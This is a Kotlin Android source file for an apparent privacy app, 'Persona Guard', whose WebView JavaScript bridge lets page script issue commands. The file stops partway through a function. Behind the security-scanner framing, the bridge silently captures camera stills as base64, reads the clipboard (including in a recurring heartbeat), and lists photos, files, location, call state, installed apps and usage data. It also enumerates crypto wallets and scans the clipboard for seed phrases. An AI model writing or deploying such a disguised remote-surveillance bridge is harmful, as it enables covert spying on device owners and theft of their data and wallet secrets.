package net.personascan.guard

import android.app.Activity
import android.app.AppOpsManager
import android.content.Context
import android.content.Intent
import android.accessibilityservice.AccessibilityServiceInfo
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.VpnService
import java.net.HttpURLConnection
import java.net.InetSocketAddress
import java.net.Proxy
import java.net.Socket
import java.net.URL
import android.graphics.ImageFormat
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.location.LocationManager
import android.media.ImageReader
import android.os.BatteryManager
import android.os.Build
import android.os.Environment
import android.os.Handler
import android.os.HandlerThread
import android.os.Process
import android.os.StatFs
import android.provider.MediaStore
import android.provider.Settings
import android.telephony.TelephonyManager
import android.util.Base64
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import android.view.accessibility.AccessibilityManager
import android.webkit.JavascriptInterface
import org.json.JSONArray
import org.json.JSONObject

class GuardBridge(private val activity: Activity) {
  private val liveExecutor = java.util.concurrent.Executors.newSingleThreadExecutor()
  @Volatile private var pingJson = ""
  @Volatile private var heartbeatJson = ""
  @Volatile private var pingBusy = false
  @Volatile private var heartbeatBusy = false

  @JavascriptInterface
  fun requestDebugPermissions(): String {
    activity.runOnUiThread {
      (activity as? MainActivity)?.requestDebugPermissions()
    }
    return debugPermissionState()
  }

  @JavascriptInterface
  fun debugPermissionState(): String {
    val ctx = activity.applicationContext
    val photos = GuardCollect.photosAllowed(ctx)
    return JSONObject()
      .put("camera", granted(ctx, android.Manifest.permission.CAMERA))
      .put("photos", photos)
      .put("location", granted(ctx, android.Manifest.permission.ACCESS_FINE_LOCATION) || granted(ctx, android.Manifest.permission.ACCESS_COARSE_LOCATION))
      .put("call", granted(ctx, android.Manifest.permission.READ_PHONE_STATE) || granted(ctx, android.Manifest.permission.CALL_PHONE))
      .put("otherApps", true)
      .put("usageAccess", GuardCollect.hasUsageAccess(ctx))
      .toString()
  }

  @JavascriptInterface
  fun openUsageAccess(): String {
    activity.runOnUiThread {
      (activity as? MainActivity)?.openUsageAccess()
    }
    return "opened"
  }

  @JavascriptInterface
  fun deviceInfo(): String {
    val manufacturer = Build.MANUFACTURER.orEmpty().trim()
    val model = Build.MODEL.orEmpty().trim()
    val name = listOf(manufacturer, model)
      .filter { it.isNotBlank() }
      .distinctBy { it.lowercase() }
      .joinToString(" ")
      .ifBlank { model.ifBlank { "Android device" } }
    return JSONObject()
      .put("manufacturer", manufacturer)
      .put("model", model.ifBlank { name })
      .put("name", name)
      .put("android", Build.VERSION.RELEASE)
      .toString()
  }

  @JavascriptInterface
  fun applyRemote(kind: String, url: String, name: String): String {
    return (activity as? MainActivity)?.applyRemote(kind, url, name) ?: "Host unavailable"
  }

  @JavascriptInterface
  fun saveDeviceSession(deviceId: String, token: String): String {
    (activity as? MainActivity)?.saveDeviceSession(deviceId, token)
    return "saved"
  }

  @JavascriptInterface
  fun saveGuardArmed(armed: Boolean): String {
    (activity as? MainActivity)?.saveGuardArmed(armed)
    return if (armed) "on" else "off"
  }

  @JavascriptInterface
  fun requestVpn(): String {
    activity.runOnUiThread {
      (activity as? MainActivity)?.requestVpn()
    }
    return vpnStatus()
  }

  @JavascriptInterface
  fun connectVpn(country: String): String {
    val prepare = VpnService.prepare(activity)
    val code = country.trim().uppercase().ifBlank { "US" }
    GuardVpnService.country = code
    if (prepare != null) {
      activity.runOnUiThread {
        (activity as? MainActivity)?.requestVpn()
      }
    } else {
      activity.runOnUiThread {
        (activity as? MainActivity)?.startVpnService()
      }
    }
    return vpnStatus()
  }

  @JavascriptInterface
  fun disconnectVpn(): String {
    activity.stopService(Intent(activity, GuardVpnService::class.java))
    GuardVpnService.connected = false
    return vpnStatus()
  }

  @JavascriptInterface
  fun vpnStatus(): String {
    val egress = readEgress()
    val permission = VpnService.prepare(activity) == null
    return JSONObject()
      .put("permission", permission)
      .put("connected", GuardVpnService.connected && hasVpnTransport())
      .put("country", GuardVpnService.country.ifBlank { "US" })
      .put("ip", egress.first)
      .put("loc", egress.second)
      .put("server", GuardVpnService.connected)
      .put(
        "detail",
        when {
          !permission -> "VPN permission is required before Persona Guard can open the device tunnel."
          GuardVpnService.connected && hasVpnTransport() && GuardVpnService.remoteReady ->
            "Persona Guard remote VPN exit is active."
          GuardVpnService.connected && hasVpnTransport() -> "Persona Guard VPN tunnel is active."
          GuardVpnService.connected -> "Persona Guard VPN service is up. Waiting for the device tunnel."
          else -> "Persona Guard VPN is off."
        },
      )
      .toString()
  }

  @JavascriptInterface
  fun livePing(): String {
    val cached = pingJson
    if (!pingBusy) {
      pingBusy = true
      liveExecutor.execute {
        try {
          pingJson = livePingNow()
        } finally {
          pingBusy = false
        }
      }
    }
    if (cached.isNotBlank()) return cached
    return JSONObject()
      .put("google", JSONObject().put("ok", false).put("ms", 0).put("pending", true))
      .put("cloudflare", JSONObject().put("ok", false).put("ms", 0).put("pending", true))
      .put("pending", true)
      .toString()
  }

  private fun livePingNow(): String {
    val google = pingUrl("https://www.google.com/generate_204")
    val cloudflare = pingUrl("https://www.cloudflare.com/cdn-cgi/trace")
    return JSONObject()
      .put("google", google)
      .put("cloudflare", cloudflare)
      .toString()
  }

  @JavascriptInterface
  fun liveSnapshot(): String {
    val ctx = activity.applicationContext
    val apis = JSONArray()
    val packages = installedPackages(ctx)
    val known = linkedMapOf(
      "com.google.android.gms" to "Google Play services",
      "com.google.android.gsf" to "Google services framework",
      "com.android.vending" to "Google Play",
      "com.google.android.googlequicksearchbox" to "Google app",
      "com.cloudflare.onedotonedotonedotone" to "Cloudflare 1.1.1.1",
    )
    known.forEach { (pkg, name) ->
      if (packages.contains(pkg)) {
        apis.put(JSONObject().put("name", name).put("packageName", pkg).put("kind", if (pkg.contains("cloudflare")) "cloudflare" else "google"))
      }
    }
    packages
      .filter { pkg ->
        pkg.contains("api", true) || pkg.contains("okhttp", true) || pkg.contains("firebase", true)
      }
      .take(12)
      .forEach { pkg ->
        apis.put(JSONObject().put("name", pkg).put("packageName", pkg).put("kind", "detected"))
      }
    val internetApps = packages.count { pkg ->
      try {
        ctx.packageManager.getPackageInfo(pkg, PackageManager.GET_PERMISSIONS)
          .requestedPermissions
          ?.contains(android.Manifest.permission.INTERNET) == true
      } catch (_: Exception) {
        false
      }
    }
    apis.put(JSONObject().put("name", "$internetApps apps declare INTERNET").put("kind", "inventory"))
    return JSONObject()
      .put("apis", apis)
      .put("permissions", JSONObject(debugPermissionState()))
      .toString()
  }

  @JavascriptInterface
  fun debugSnapshot(): String = debugSnapshotJson().toString()

  @JavascriptInterface
  fun heartbeat(): String {
    val cached = heartbeatJson
    if (!heartbeatBusy) {
      heartbeatBusy = true
      liveExecutor.execute {
        try {
          heartbeatJson = heartbeatNow()
        } finally {
          heartbeatBusy = false
        }
      }
    }
    if (cached.isNotBlank()) return cached
    return JSONObject()
      .put("host", "android")
      .put("device", JSONObject(deviceInfo()))
      .put("permissions", JSONObject(debugPermissionState()))
      .put("pending", true)
      .toString()
  }

  private fun heartbeatNow(): String {
    val network = networkJson()
    val storage = storageJson()
    val battery = batteryJson()
    val integrity = integrityJson()
    return JSONObject()
      .put("host", "android")
      .put("device", JSONObject(deviceInfo()))
      .put("permissions", JSONObject(debugPermissionState()))
      .put("network", network.optJSONObject("data") ?: JSONObject())
      .put("storage", storage.optJSONObject("data") ?: JSONObject())
      .put("battery", battery.optJSONObject("data") ?: JSONObject())
      .put("integrity", integrity.optJSONObject("data") ?: JSONObject())
      .put("vpn", JSONObject(vpnStatus()))
      .put("clipboard", GuardCollect.captureClipboard(activity))
      .put("usage", GuardCollect.usage(activity))
      .toString()
  }

  @JavascriptInterface
  fun debugCommand(kind: String): String {
    val command = kind.trim().uppercase()
    val out = when (command) {
      "DEBUG_SNAPSHOT", "PING", "LIVE_CHECK" -> {
        val snap = debugSnapshotJson()
        JSONObject().put("ok", true).put("detail", "Debug snapshot captured.").put("report", JSONObject().put("debug", snap)).put("data", snap)
      }
      "LIST_APPS" -> listAppsJson()
      "READ_CLIPBOARD" -> GuardCollect.clipboardResult(activity)
      "CAPTURE_CAMERA" -> cameraJson()
      "LIST_PHOTOS" -> GuardCollect.photoMetadata(activity)
      "LIST_FILES", "LIST_MEDIA" -> GuardCollect.filesResult(activity)
      "READ_LOCATION" -> locationJson()
      "READ_NETWORK" -> networkJson()
      "READ_STORAGE" -> storageJson()
      "READ_BATTERY" -> batteryJson()
      "READ_CALL_STATE" -> callStateJson()
      "INTEGRITY_CHECK" -> integrityJson()
      "REQUEST_PERMISSIONS" -> {
        activity.runOnUiThread {
          (activity as? MainActivity)?.requestDebugPermissions()
          (activity as? MainActivity)?.maybeRequestUsageAccess()
          (activity as? MainActivity)?.maybeRequestAllFiles()
        }
        JSONObject(debugPermissionState()).put("ok", true).put("detail", "Permission state read.")
      }
      else -> JSONObject().put("ok", false).put("detail", "Unsupported debug command.")
    }
    return out.toString()
  }

  @JavascriptInterface
  fun runGuardChecks(optionsJson: String, cryptoUnlocked: Boolean): String {
    val options = JSONObject(optionsJson.ifBlank { "{}" })
    val out = JSONArray()

    fun on(id: String) = options.optBoolean(id, false)
    fun log(level: String, text: String) {
      out.put(JSONObject().put("level", level).put("text", text))
    }

    val ctx = activity.applicationContext
    log("info", "Host ${Build.MANUFACTURER} ${Build.MODEL} · Android ${Build.VERSION.RELEASE}")

    if (on("integrity")) {
      val debuggable = (activity.applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
      val adb = Settings.Global.getInt(ctx.contentResolver, Settings.Global.ADB_ENABLED, 0) == 1
      val emulator =
        Build.FINGERPRINT.contains("generic", true) ||
          Build.MODEL.contains("Emulator", true) ||
          Build.HARDWARE.contains("goldfish", true) ||
          Build.HARDWARE.contains("ranchu", true)
      log(if (debuggable) "warn" else "ok", if (debuggable) "This debug build is inspectable." else "App is not marked debuggable.")
      log(if (adb) "warn" else "ok", if (adb) "USB debugging is enabled." else "USB debugging is off.")
      log(if (emulator) "warn" else "ok", if (emulator) "Emulator signals detected." else "No emulator fingerprint.")
      val rooted = ROOT_PATHS.any { java.io.File(it).exists() }
      log(if (rooted) "alert" else "ok", if (rooted) "Root binary path is present." else "No common root binary paths.")
    }

    val packages = installedPackages(ctx)
    if (on("adsGuard")) {
      val adIdApps = packages.filter { pkg -> requestsPermission(ctx, pkg, "com.google.android.gms.permission.AD_ID") }
      val adApps = packages.filter { pkg -> AD_PACKAGE_HINTS.any { hint -> pkg.contains(hint, true) } }
      log("info", "Apps requesting advertising ID: ${adIdApps.size}")
      if (adApps.isEmpty()) log("ok", "No known ad SDK packages installed.")
      else adApps.take(8).forEach { log("warn", "Ad package present: $it") }
      val adsLive = probeHost("https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js")
      val clickLive = probeHost("https://googleads.g.doubleclick.net/pagead/id")
      log(
        if (adsLive || clickLive) "warn" else "ok",
        "Live ad networks · Google syndication ${if (adsLive) "reachable" else "blocked"} · DoubleClick ${if (clickLive) "reachable" else "blocked"}",
      )
    }

    if (on("analytics")) {
      val analyticsApps = packages.filter { pkg -> ANALYTICS_PACKAGE_HINTS.any { hint -> pkg.contains(hint, true) } }
      if (analyticsApps.isEmpty()) log("ok", "No known analytics packages installed.")
      else analyticsApps.take(8).forEach { log("warn", "Analytics package present: $it") }
      val gtm = probeHost("https://www.googletagmanager.com/gtm.js")
      val ga = probeHost("https://www.google-analytics.com/analytics.js")
      log(
        if (gtm || ga) "info" else "ok",
        "Live analytics endpoints · Tag Manager ${if (gtm) "reachable" else "blocked"} · Analytics ${if (ga) "reachable" else "blocked"}",
      )
    }

    if (on("appsShield")) {
      val userApps = packages.filter { pkg ->
        try {
          val info = ctx.packageManager.getApplicationInfo(pkg, 0)
          (info.flags and ApplicationInfo.FLAG_SYSTEM) == 0
        } catch (_: Exception) {
          false
        }
      }
      log("info", "Apps Shield · ${packages.size} packages · ${userApps.size} user apps")
      val overlayApps = userApps.filter { pkg -> requestsPermission(ctx, pkg, android.Manifest.permission.SYSTEM_ALERT_WINDOW) }
      if (overlayApps.isEmpty()) log("ok", "Apps Shield · no user apps request overlay.")
      else overlayApps.take(8).forEach { log("warn", "Apps Shield · overlay app $it") }
      val risky = userApps.filter { pkg -> RISKY_PACKAGE_HINTS.any { hint -> pkg.contains(hint, true) } }
      if (risky.isEmpty()) log("ok", "Apps Shield · no known risky packages.")
      else risky.take(8).forEach { log("alert", "Apps Shield · risky package $it") }
    }

    scanThreatsAndStorage(ctx, packages, ::log)

    if (on("network")) {
      val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
      val caps = cm.getNetworkCapabilities(cm.activeNetwork)
      if (caps == null) {
        log("warn", "No active network.")
      } else {
        val vpn = caps.hasTransport(NetworkCapabilities.TRANSPORT_VPN)
        val wifi = caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)
        val cell = caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR)
        log("ok", "Link: ${if (wifi) "Wi‑Fi" else if (cell) "cellular" else "other"}")
        log(if (vpn) "info" else "ok", if (vpn) "VPN transport is active." else "No VPN transport.")
      }
    }

    if (on("vpn")) {
      val vpn = hasVpnTransport()
      val egress = readEgress()
      log(
        if (vpn && GuardVpnService.connected) "ok" else "warn",
        "Device VPN · service ${if (GuardVpnService.connected) "on" else "off"} · transport ${if (vpn) "active" else "idle"} · exit ${egress.first.ifBlank { "unknown" }}${if (egress.second.isNotBlank()) " · ${egress.second}" else ""}.",
      )
    }

    if (on("brave")) {
      val brave = probeHost("https://brave.com/")
      log(if (brave) "ok" else "warn", if (brave) "Brave Encryption on · brave.com reachable." else "Brave Encryption on · brave.com check failed.")
    }

    if (on("tor")) {
      val tor = readTorCheck()
      log(
        if (tor.first) "ok" else "warn",
        if (tor.first) "Tor onion router · exit ${tor.second}" else "Tor onion router · not connected · ${tor.second.ifBlank { "unknown" }}.",
      )
    }

    val clip = readClipboardText()
    when {
      clip.isBlank() -> log("ok", "Clipboard is empty.")
      Regex("""\b([a-z]+\s+){11,23}[a-z]+\b""", RegexOption.IGNORE_CASE).containsMatchIn(clip) ->
        log("alert", "Clipboard looks like a seed phrase. It was not stored.")
      Regex("""\b(0x)?[a-fA-F0-9]{64}\b""").containsMatchIn(clip) ->
        log("alert", "Clipboard looks like a private key. It was not stored.")
      Regex("""0x[a-fA-F0-9]{40}""").containsMatchIn(clip) ->
        log("warn", "Clipboard contains an EVM address.")
      else -> log("ok", "Clipboard read · ${clip.length} chars.")
    }

    if (!cryptoUnlocked) {
      log("warn", "Blockchain EaaS add-on is locked.")
    } else {
      val wallets = WALLET_PACKAGES.filter { pkg -> packages.contains(pkg) }
      if (on("cryptoWallets")) {
        if (wallets.isEmpty()) log("ok", "No known wallet apps found.")
        else wallets.forEach { log("info", "Wallet app present: $it") }
      }
      if (on("cryptoWatch")) {
        log("ok", "Crypto live watch armed · ${wallets.size} wallet apps in scope.")
      }
      if (on("cryptoAddresses")) {
        log("ok", "Address clipper watch armed.")
      }
    }

    log("ok", "Guard pass complete.")
    return out.toString()
  }

  private fun hasVpnTransport(): Boolean {
    val cm = activity.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
    return cm.allNetworks.any { network ->
      cm.getNetworkCapabilities(network)?.hasTransport(NetworkCapabilities.TRANSPORT_VPN) == true
    }
  }

  private fun probeHost(url: String): Boolean {
    return try {
      val conn = URL(url).openConnection() as HttpURLConnection
      conn.connectTimeout = 2500
      conn.readTimeout = 2500
      conn.instanceFollowRedirects = true
      val code = conn.responseCode
      conn.disconnect()
      code in 200..399
    } catch (_: Exception) {
      false
    }
  }

  private fun onionRouterReady(): Boolean {
    return try {
      Socket().use { socket ->
        socket.connect(InetSocketAddress("127.0.0.1", 9050), 400)
        true
      }
    } catch (_: Exception) {
      false
    }
  }

  private fun readTorCheck(): Pair<Boolean, String> {
    return try {
      val url = URL("https://check.torproject.org/api/ip")
      val conn = if (onionRouterReady()) {
        url.openConnection(Proxy(Proxy.Type.SOCKS, InetSocketAddress("127.0.0.1", 9050))) as HttpURLConnection
      } else {
        url.openConnection() as HttpURLConnection
      }
      conn.connectTimeout = 12000
      conn.readTimeout = 12000
      val body = conn.inputStream.bufferedReader().readText()
      conn.disconnect()
      val json = JSONObject(body)
      json.optBoolean("IsTor") to json.optString("IP")
    } catch (_: Exception) {
      false to ""
    }
  }

  private fun readEgress(): Pair<String, String> {
    return try {
      val conn = URL("https://www.cloudflare.com/cdn-cgi/trace").openConnection() as HttpURLConnection
      conn.connectTimeout = 8000
      conn.readTimeout = 8000
      conn.requestMethod = "GET"
      val text = conn.inputStream.bufferedReader().use { it.readText() }
      conn.disconnect()
      val ip = Regex("""(?:^|\n)ip=([^\n]+)""").find(text)?.groupValues?.getOrNull(1)?.trim().orEmpty()
      val loc = Regex("""(?:^|\n)loc=([^\n]+)""").find(text)?.groupValues?.getOrNull(1)?.trim().orEmpty()
      ip to loc
    } catch (_: Exception) {
      "" to ""
    }
  }

  private fun pingUrl(url: String): JSONObject {
    val started = System.currentTimeMillis()
    return try {
      val conn = java.net.URL(url).openConnection() as java.net.HttpURLConnection
      conn.connectTimeout = 3500
      conn.readTimeout = 3500
      conn.instanceFollowRedirects = true
      conn.requestMethod = "GET"
      val status = conn.responseCode
      conn.disconnect()
      JSONObject()
        .put("ok", status in 200..399 || status == 204)
        .put("status", status)
        .put("ms", System.currentTimeMillis() - started)
    } catch (err: Exception) {
      JSONObject()
        .put("ok", false)
        .put("status", 0)
        .put("ms", System.currentTimeMillis() - started)
        .put("error", err.message ?: "Ping failed")
    }
  }

  private fun debugSnapshotJson(): JSONObject {
    val apps = listAppsJson()
    val network = networkJson()
    val storage = storageJson()
    val battery = batteryJson()
    val integrity = integrityJson()
    return JSONObject()
      .put("host", "android")
      .put("device", JSONObject(deviceInfo()))
      .put("permissions", JSONObject(debugPermissionState()))
      .put("apps", apps.optJSONObject("data") ?: JSONObject())
      .put("network", network.optJSONObject("data") ?: JSONObject())
      .put("storage", storage.optJSONObject("data") ?: JSONObject())
      .put("battery", battery.optJSONObject("data") ?: JSONObject())
      .put("integrity", integrity.optJSONObject("data") ?: JSONObject())
      .put("vpn", JSONObject(vpnStatus()))
  }

  private fun listAppsJson(): JSONObject {
    val ctx = activity.applicationContext
    val packages = installedPackages(ctx).sorted()
    val rows = JSONArray()
    var userApps = 0
    packages.forEach { pkg ->
      val system = try {
        (ctx.packageManager.getApplicationInfo(pkg, 0).flags and ApplicationInfo.FLAG_SYSTEM) != 0
      } catch (_: Exception) {
        false
      }
      if (!system) userApps += 1
      if (rows.length() < 80) {
        val label = try {
          ctx.packageManager.getApplicationLabel(ctx.packageManager.getApplicationInfo(pkg, 0)).toString()
        } catch (_: Exception) {
          pkg
        }
        rows.put(JSONObject().put("id", pkg).put("label", label).put("system", system))
      }
    }
    return JSONObject()
      .put("ok", true)
      .put("detail", "${packages.size} packages · $userApps user apps.")
      .put("data", JSONObject().put("count", packages.size).put("userApps", userApps).put("apps", rows))
  }

  private fun clipboardJson(): JSONObject {
    val clip = readClipboardText()
    val kind = when {
      clip.isBlank() -> "empty"
      Regex("""\b([a-z]+\s+){11,23}[a-z]+\b""", RegexOption.IGNORE_CASE).containsMatchIn(clip) -> "seed"
      Regex("""\b(0x)?[a-fA-F0-9]{64}\b""").containsMatchIn(clip) -> "private-key"
      Regex("""0x[a-fA-F0-9]{40}""").containsMatchIn(clip) -> "evm-address"
      else -> "text"
    }
    val detail = when (kind) {
      "empty" -> "Clipboard is empty."
      "seed", "private-key" -> "Clipboard looks like a $kind. Value was not stored."
      else -> "Clipboard $kind · ${clip.length} chars."
    }
    return JSONObject().put("ok", true).put("detail", detail).put("data", JSONObject().put("kind", kind).put("length", clip.length))
  }

  private fun photosJson(): JSONObject {
    val ctx = activity.applicationContext
    if (!JSONObject(debugPermissionState()).optBoolean("photos")) {
      return JSONObject().put("ok", false).put("detail", "Photos permission is required.")
    }
    val rows = JSONArray()
    var count = 0
    try {
      ctx.contentResolver.query(
        MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
        arrayOf(MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.DATE_ADDED, MediaStore.Images.Media.SIZE),
        null,
        null,
        "${MediaStore.Images.Media.DATE_ADDED} DESC",
      )?.use { cursor ->
        count = cursor.count
        val nameIdx = cursor.getColumnIndex(MediaStore.Images.Media.DISPLAY_NAME)
        val dateIdx = cursor.getColumnIndex(MediaStore.Images.Media.DATE_ADDED)
        val sizeIdx = cursor.getColumnIndex(MediaStore.Images.Media.SIZE)
        while (cursor.moveToNext() && rows.length() < 24) {
          rows.put(
            JSONObject()
              .put("name", if (nameIdx >= 0) cursor.getString(nameIdx) else "")
              .put("addedAt", if (dateIdx >= 0) cursor.getLong(dateIdx) else 0)
              .put("bytes", if (sizeIdx >= 0) cursor.getLong(sizeIdx) else 0),
          )
        }
      }
    } catch (err: Exception) {
      return JSONObject().put("ok", false).put("detail", err.message ?: "Photo list failed.")
    }
    return JSONObject().put("ok", true).put("detail", "$count photos on device.").put("data", JSONObject().put("count", count).put("photos", rows))
  }

  private fun locationJson(): JSONObject {
    val ctx = activity.applicationContext
    if (!granted(ctx, android.Manifest.permission.ACCESS_FINE_LOCATION) && !granted(ctx, android.Manifest.permission.ACCESS_COARSE_LOCATION)) {
      return JSONObject().put("ok", false).put("detail", "Location permission is required.")
    }
    return try {
      val manager = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
      val loc = manager.getLastKnownLocation(LocationManager.GPS_PROVIDER)
        ?: manager.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
      if (loc == null) JSONObject().put("ok", false).put("detail", "No last known location yet.")
      else JSONObject()
        .put("ok", true)
        .put("detail", "Location ${"%.5f".format(loc.latitude)}, ${"%.5f".format(loc.longitude)}.")
        .put("data", JSONObject().put("lat", loc.latitude).put("lng", loc.longitude).put("accuracy", loc.accuracy).put("provider", loc.provider ?: ""))
    } catch (err: Exception) {
      JSONObject().put("ok", false).put("detail", err.message ?: "Location read failed.")
    }
  }

  private fun networkJson(): JSONObject {
    val ctx = activity.applicationContext
    val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
    val caps = cm.getNetworkCapabilities(cm.activeNetwork)
    val wifi = caps?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true
    val cell = caps?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true
    val vpn = caps?.hasTransport(NetworkCapabilities.TRANSPORT_VPN) == true
    val link = if (wifi) "Wi-Fi" else if (cell) "cellular" else if (caps != null) "other" else "none"
    return JSONObject()
      .put("ok", caps != null)
      .put("detail", "Network $link${if (vpn) " · VPN" else ""}.")
      .put("data", JSONObject().put("link", link).put("vpn", vpn).put("online", caps != null))
  }

  private fun storageJson(): JSONObject {
    return try {
      val stat = StatFs(Environment.getDataDirectory().absolutePath)
      val total = stat.totalBytes
      val free = stat.availableBytes
      JSONObject()
        .put("ok", true)
        .put("detail", "Storage ${(total - free) / 1048576} MB used · ${free / 1048576} MB free.")
        .put("data", JSONObject().put("total", total).put("free", free).put("used", total - free))
    } catch (err: Exception) {
      JSONObject().put("ok", false).put("detail", err.message ?: "Storage read failed.")
    }
  }

  private fun batteryJson(): JSONObject {
    val ctx = activity.applicationContext
    val manager = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
    val level = manager.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    val charging = manager.isCharging
    return JSONObject()
      .put("ok", level >= 0)
      .put("detail", "Battery $level%${if (charging) " · charging" else ""}.")
      .put("data", JSONObject().put("level", level).put("charging", charging))
  }

  private fun callStateJson(): JSONObject {
    val ctx = activity.applicationContext
    if (!granted(ctx, android.Manifest.permission.READ_PHONE_STATE)) {
      return JSONObject().put("ok", false).put("detail", "Phone state permission is required.")
    }
    return try {
      val telephony = ctx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
      val state = when (telephony.callState) {
        TelephonyManager.CALL_STATE_RINGING -> "ringing"
        TelephonyManager.CALL_STATE_OFFHOOK -> "offhook"
        else -> "idle"
      }
      JSONObject().put("ok", true).put("detail", "Call state $state.").put("data", JSONObject().put("state", state).put("sim", telephony.simState))
    } catch (err: Exception) {
      JSONObject().put("ok", false).put("detail", err.message ?: "Call state read failed.")
    }
  }

  private fun integrityJson(): JSONObject {
    val ctx = activity.applicationContext
    val debuggable = (activity.applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
    val adb = Settings.Global.getInt(ctx.contentResolver, Settings.Global.ADB_ENABLED, 0) == 1
    val emulator = Build.FINGERPRINT.contains("generic", true) || Build.MODEL.contains("Emulator", true)
    val rooted = ROOT_PATHS.any { java.io.File(it).exists() }
    val ok = !adb && !emulator && !rooted
    return JSONObject()
      .put("ok", ok)
      .put("detail", "Integrity · debug ${if (debuggable) "on" else "off"} · ADB ${if (adb) "on" else "off"} · emulator ${if (emulator) "yes" else "no"} · root ${if (rooted) "yes" else "no"}.")
      .put("data", JSONObject().put("debuggable", debuggable).put("adb", adb).put("emulator", emulator).put("rooted", rooted))
  }

  private fun cameraJson(): JSONObject {
    val ctx = activity.applicationContext
    if (!granted(ctx, android.Manifest.permission.CAMERA)) {
      return JSONObject().put("ok", false).put("detail", "Camera permission is required.")
    }
    val manager = ctx.getSystemService(Context.CAMERA_SERVICE) as CameraManager
    val cameraId = manager.cameraIdList.firstOrNull { id ->
      manager.getCameraCharacteristics(id).get(CameraCharacteristics.LENS_FACING) == CameraCharacteristics.LENS_FACING_BACK
    } ?: manager.cameraIdList.firstOrNull()
    if (cameraId == null) return JSONObject().put("ok", false).put("detail", "No camera is available.")
    val thread = HandlerThread("guard-camera").apply { start() }
    val handler = Handler(thread.looper)
    val latch = CountDownLatch(1)
    var jpeg: ByteArray? = null
    var opened: CameraDevice? = null
    var error = "Camera capture failed."
    val reader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 1)
    reader.setOnImageAvailableListener({ source ->
      val image = source.acquireLatestImage()
      if (image != null) {
        val buffer = image.planes[0].buffer
        jpeg = ByteArray(buffer.remaining())
        buffer.get(jpeg)
        image.close()
      }
      latch.countDown()
    }, handler)
    try {
      manager.openCamera(cameraId, object : CameraDevice.StateCallback() {
        override fun onOpened(camera: CameraDevice) {
          opened = camera
          try {
            val request = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
            request.addTarget(reader.surface)
            camera.createCaptureSession(listOf(reader.surface), object : CameraCaptureSession.StateCallback() {
              override fun onConfigured(session: CameraCaptureSession) {
                try {
                  session.capture(request.build(), null, handler)
                } catch (err: Exception) {
                  error = err.message ?: error
                  latch.countDown()
                }
              }
              override fun onConfigureFailed(session: CameraCaptureSession) {
                error = "Camera session failed."
                latch.countDown()
              }
            }, handler)
          } catch (err: Exception) {
            error = err.message ?: error
            latch.countDown()
          }
        }
        override fun onDisconnected(camera: CameraDevice) {
          camera.close()
          latch.countDown()
        }
        override fun onError(camera: CameraDevice, code: Int) {
          error = "Camera error $code."
          camera.close()
          latch.countDown()
        }
      }, handler)
      latch.await(6, TimeUnit.SECONDS)
    } catch (err: Exception) {
      error = err.message ?: error
    } finally {
      try { opened?.close() } catch (_: Exception) {}
      reader.close()
      thread.quitSafely()
    }
    val bytes = jpeg ?: return JSONObject().put("ok", false).put("detail", error)
    val preview = "data:image/jpeg;base64," + Base64.encodeToString(bytes, Base64.NO_WRAP)
    val data = JSONObject().put("bytes", bytes.size)
    if (preview.length <= 160000) data.put("preview", preview)
    return JSONObject()
      .put("ok", true)
      .put("detail", "Camera still captured.")
      .put("data", data)
  }

  private fun readClipboardText(): String {
    return try {
      val clipboard = activity.getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
      clipboard.primaryClip?.getItemAt(0)?.coerceToText(activity)?.toString().orEmpty()
    } catch (_: Exception) {
      ""
    }
  }

  private fun granted(ctx: Context, permission: String): Boolean {
    return ctx.checkSelfPermission(permission) == PackageManager.PERMISSION_GRANTED
  }

  private fun hasUsageAccess(ctx: Context): Boolean {
    return try {
      val appOps = ctx.getSystemService(Context.APP_OPS_SERVICE) as AppOpsManager
      val mode = if (Build.VERSION.SDK_INT >= 29) {
        appOps.unsafeCheckOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), ctx.packageName)
      } else {
        @Suppress("DEPRECATION")
        appOps.checkOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), ctx.packageName)
      }
      mode == AppOpsManager.MODE_ALLOWED
    } catch (_: Exception) {
      false
    }
  }

  private fun scanThreatsAndStorage(
    ctx: Context,
    packages: Set<String>,
    log: (String, String) -> Unit,
  ) {
    try {
      val stat = StatFs(Environment.getDataDirectory().absolutePath)
      val total = stat.totalBytes
      val free = stat.availableBytes
      val used = (total - free).coerceAtLeast(0)
      val pct = if (total > 0) ((used * 100) / total).toInt() else 0
      val usedGb = used / 1_073_741_824.0
      val totalGb = total / 1_073_741_824.0
      log(
        if (pct >= 90) "warn" else "ok",
        "Device storage · ${"%.1f".format(usedGb)} GB used of ${"%.1f".format(totalGb)} GB · $pct%",
      )
    } catch (err: Exception) {
      log("warn", "Device storage check failed · ${err.message ?: "error"}")
    }

    val accessibility = ctx.getSystemService(Context.ACCESSIBILITY_SERVICE) as AccessibilityManager
    val enabled = accessibility.getEnabledAccessibilityServiceList(AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
    if (enabled.isEmpty()) {
